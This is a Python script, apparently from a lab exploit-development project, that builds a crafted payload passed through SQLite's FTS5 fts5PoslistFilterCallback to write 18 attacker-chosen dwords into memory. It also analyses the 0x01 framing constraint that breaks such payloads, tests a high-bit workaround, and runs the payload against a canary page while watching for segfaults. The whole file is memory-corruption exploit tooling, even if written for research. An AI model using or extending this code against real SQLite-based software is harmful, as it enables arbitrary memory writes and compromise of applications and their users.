#!/usr/bin/env python3
"""exp_framing.py - the fts5PoslistFilterCallback 0x01 framing constraint on
72 bytes of chosen values (static mount, 18 dwords), and mitigations.

The 901-byte payload is the last chunk appended by fts5PoslistFilterCallback.
The scanner walks varints and treats every 0x01 at a varint start as a column
separator: the following varint is the column number (colset = {0} for the
query `tx('c0 : a')`).  `01 00` (column 0) is kept and stays "on"; any other
`01 XX` switches the filter off until the next `01 00`: the bytes in between
are dropped from the copied payload.

The op struct bytes of a SetCookie value are v.to_bytes(4,'big') (p3 is
stored little-endian as bswap32(v)); the memory dword written is v.
"""
import os, random, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

OFF = 0x10


def scan_bad(payload):
    """Return the list of (pos, next_bytes) bad 0x01 markers (simplified model
    of the scanner: any 0x01 at a varint start whose following varint != 0)."""
    p = payload
    n = len(p)
    i = 0
    est = 1
    bad = []
    while i < n:
        while i < n and p[i] != 0x01:
            iEnd = i + 9
            while p[i] & 0x80 and i + 1 < iEnd:
                i += 1
            i += 1
        if i >= n:
            break
        # p[i] == 0x01 at a varint start
        j = i + 1
        v = 0
        k = 0
        while j < n and k < 9:
            c = p[j]; j += 1; k += 1
            v = (v << 7) | (c & 0x7f)
            if not (c & 0x80):
                break
        if v != 0 and est:
            bad.append((i, v, p[i:i + 6].hex()))
            est = 0
        elif v == 0:
            est = 1
        i = j
    return bad


def build_payload(values, p2_mode='plain'):
    """p2_mode: 'plain' -> P2=0..N-1 ; 'hi' -> P2=0x80000000+k (0x80 before p3) ;
    'auto' -> per dword: plain, or hi when byte0 of the value (big-endian) is 0x01."""
    ops = [gen_w80.OP('SetCookie', p1=2, p2=301, p3=gen_w80.bswap32(lab.CAN + OFF - 36))]
    for k, v in enumerate(values):
        p2 = k
        if p2_mode == 'hi' or (p2_mode == 'auto' and (v >> 24) == 0x01):
            p2 = 0x80000000 | k
        ops.append(gen_w80.OP('SetCookie', p1=2, p2=p2, p3=gen_w80.bswap32(v)))
    ops.append(gen_w80.OP('Halt'))
    return gen_w80.mkprog.make_payload(ops)


def unit_cases():
    print('== unit cases (one 4-byte value, plain P2) ==')
    for v in [0x11223344, 0x01020304, 0x01000000, 0x00010203, 0x82010304, 0x00000102, 0x02010000]:
        pay = build_payload([v])
        ok, est, out = gen_w80.check(pay)
        print('  v=%08x bytesBE=%s plain: framing=%s%s   hiP2: framing=%s' % (
            v, v.to_bytes(4, 'big').hex(), ok, (' bad@%d' % scan_bad(pay)[0][0]) if (not ok and scan_bad(pay)) else '',
            gen_w80.check(build_payload([v], 'hi'))[0]))


def random_sets(n=300, nwords=18, seed=1234):
    rng = random.Random(seed)
    res = {'plain': 0, 'hi': 0, 'auto': 0}
    cat = {'tot': 0, 'bad_byte0': 0, 'bad_other': 0, 'fixed_auto': 0, 'unfixed': 0}
    for _ in range(n):
        vals = [rng.getrandbits(32) for _ in range(nwords)]
        for mode in res:
            ok, _, _ = gen_w80.check(build_payload(vals, mode))
            res[mode] += ok
        cat['tot'] += 1
        okp, _, _ = gen_w80.check(build_payload(vals, 'plain'))
        if not okp:
            bad = scan_bad(build_payload(vals, 'plain'))
            # positions of p3 byte0 in the payload: slot k (k=1..nwords) offset 40*k+12
            b0 = set(40 * (k + 1) + 12 for k in range(nwords))
            if all(b[0] in b0 for b in bad):
                cat['bad_byte0'] += 1
            else:
                cat['bad_other'] += 1
            oka, _, _ = gen_w80.check(build_payload(vals, 'auto'))
            if oka:
                cat['fixed_auto'] += 1
            else:
                cat['unfixed'] += 1
    print('== random 18-dword value sets (%d seeds) ==' % n)
    print('  framing pass: plain=%d/%d  hiP2(all)=%d/%d  auto(byte0 -> hiP2)=%d/%d' % (
        res['plain'], n, res['hi'], n, res['auto'], n))
    print('  plain failures: %d (bad at byte0 of a dword only: %d, other positions: %d) ; auto fixed %d, unfixed %d' % (
        n - res['plain'], cat['bad_byte0'], cat['bad_other'], cat['fixed_auto'], cat['unfixed']))


def runtime_case():
    print('== runtime (static mount, 18 dwords at CAN+0x10) ==')
    values = [(0x10101010 + k * 0x01010101) & 0xffffffff for k in range(18)]
    values[5] = 0x01020304          # bad 0x01 at byte0 of dword 5 (no mitigation)
    for mode in ('plain', 'auto'):
        pay = build_payload(values, mode)
        ok, est, out = gen_w80.check(pay)
        print('  mode=%-5s framing=%s bad=%s' % (mode, ok, [(b[0], b[2]) for b in scan_bad(pay)][:2]))
        db = os.path.join(lab.WORK, 'fr_%s.db' % mode)
        gen_w80.build_static(db, pay)
        p = lab.run(db, os.path.join(lab.WORK, 'ofr_%s.db' % mode),
                    {'W80_DUMP': '1', 'NB_SETCOOKIE': '1'})
        pages = lab.parse_dump(p.stderr)
        got = pages.get('canary1')
        if got:
            written = sum(1 for k in range(18)
                          if got[OFF + 4 * k:OFF + 4 * k + 4] == values[k].to_bytes(4, 'little'))
            print('    rc-line=%s segv=%s ; dwords correct at +0x10: %d/18' % (
                (p.stdout.strip()[:70] or '(none)'), 'NBSEGV' in p.stderr, written))
            if written < 18:
                print(lab.hexdump(got[OFF:OFF + 0x50], OFF, 0x50))
            else:
                print('    all 72 bytes OK (P2=0x80000005 on dword 5)')


if __name__ == '__main__':
    which = sys.argv[1] if len(sys.argv) > 1 else 'all'
    if which in ('all', 'unit'):
        unit_cases()
    if which in ('all', 'rand'):
        random_sets()
    if which in ('all', 'rt'):
        runtime_case()
